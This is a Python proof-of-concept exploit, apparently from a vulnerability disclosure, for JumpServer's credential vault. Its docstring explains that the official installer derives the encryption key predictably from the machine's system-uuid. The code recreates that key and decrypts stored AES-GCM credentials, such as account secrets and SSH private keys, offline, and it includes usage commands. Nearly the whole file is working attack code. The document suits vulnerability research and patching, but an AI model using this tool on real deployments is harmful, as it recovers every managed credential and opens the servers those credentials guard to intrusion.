#!/usr/bin/env python3
"""
PoC: JumpServer credential-vault decryption with a known/predicted SECRET_KEY.
CWE-330 + CWE-321. Dynamically verified against jumpserver/jms_all:v4.10.16.

Root cause:
  - All EncryptTextField columns (Account.secret, ssh_key.private_key, access_key.secret,
    temp_token.secret, connection_token.input_secret, ...) are AES-GCM encrypted under
    settings.SECRET_KEY (apps/common/db/utils.py Encryptor -> apps/common/utils/crypto.py
    get_aes_crypto(key=None) defaults key=settings.SECRET_KEY).
  - The official installer (installer/scripts/gists/common.sh random_str) generates
    SECRET_KEY (len 48) as sha256(dmidecode system-uuid)[:48] when run as root with
    dmidecode -> predictable where the system-uuid is knowable.

So: known/predicted SECRET_KEY + any credential ciphertext (DB backup, DB read, or the
attr_rules blind-read primitive) => offline plaintext recovery of every managed credential.

This PoC decrypts a ciphertext given the SECRET_KEY, replicating JumpServer's AES-GCM
scheme. If your SECRET_KEY came from the installer's dmidecode path, derive it with:
    SECRET_KEY = hashlib.sha256(system_uuid.encode()).hexdigest()[:48]

Usage:
    # decrypt one ciphertext with a known key
    python3 poc_secret_key_decrypt.py --key <SECRET_KEY> --cipher '<base64-ciphertext>'

    # derive the installer key from a known system-uuid, then decrypt
    python3 poc_secret_key_decrypt.py --system-uuid <UUID> --cipher '<ciphertext>'

Dependencies: pip install pycryptodome
"""
import argparse
import base64
import hashlib
import sys


def derive_installer_secret_key(system_uuid: str) -> str:
    # installer/scripts/gists/common.sh: sha256(system-uuid) | head -c 48
    return hashlib.sha256(system_uuid.encode()).hexdigest()[:48]


def _process_key(key: str) -> bytes:
    # Mirrors JumpServer AESCryptoGCM.process_key: first 32 bytes of the key (SECRET_KEY
    # is 48 chars, so key[:32]); pad to 32 if shorter.
    kb = key.encode('utf-8')
    return kb[:32] if len(kb) >= 32 else kb.ljust(32, b'\x00')


def decrypt_gcm(secret_key: str, stored: str) -> str:
    """
    JumpServer AESCryptoGCM output = b64(header[16]) + b64(nonce[16]) + b64(tag[16]) +
    b64(ciphertext). The first 72 chars are the three 24-char base64 blocks; header is used
    as GCM AAD (cipher.update(header)).
    """
    from Crypto.Cipher import AES

    key = _process_key(secret_key)
    metadata = stored[:72]
    header = base64.b64decode(metadata[:24])
    nonce = base64.b64decode(metadata[24:48])
    tag = base64.b64decode(metadata[48:72])
    ct = base64.b64decode(stored[72:])
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    cipher.update(header)
    return cipher.decrypt_and_verify(ct, tag).decode('utf-8')


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", help="known SECRET_KEY")
    ap.add_argument("--system-uuid", help="SMBIOS system-uuid to derive installer SECRET_KEY")
    ap.add_argument("--cipher", required=True, help="credential ciphertext (as stored in DB)")
    args = ap.parse_args()

    if args.system_uuid:
        args.key = derive_installer_secret_key(args.system_uuid)
        print(f"[*] Derived SECRET_KEY from system-uuid: {args.key}")
    if not args.key:
        print("[-] provide --key or --system-uuid"); sys.exit(1)

    try:
        plain = decrypt_gcm(args.key, args.cipher)
        print(f"[+] DECRYPTED plaintext credential: {plain!r}")
    except Exception as e:
        print(f"[-] decryption failed: {e}")
        print("    (verify the SECRET_KEY, and that SECURITY_DATA_CRYPTO_ALGO is the default 'aes'/GCM)")


if __name__ == "__main__":
    main()
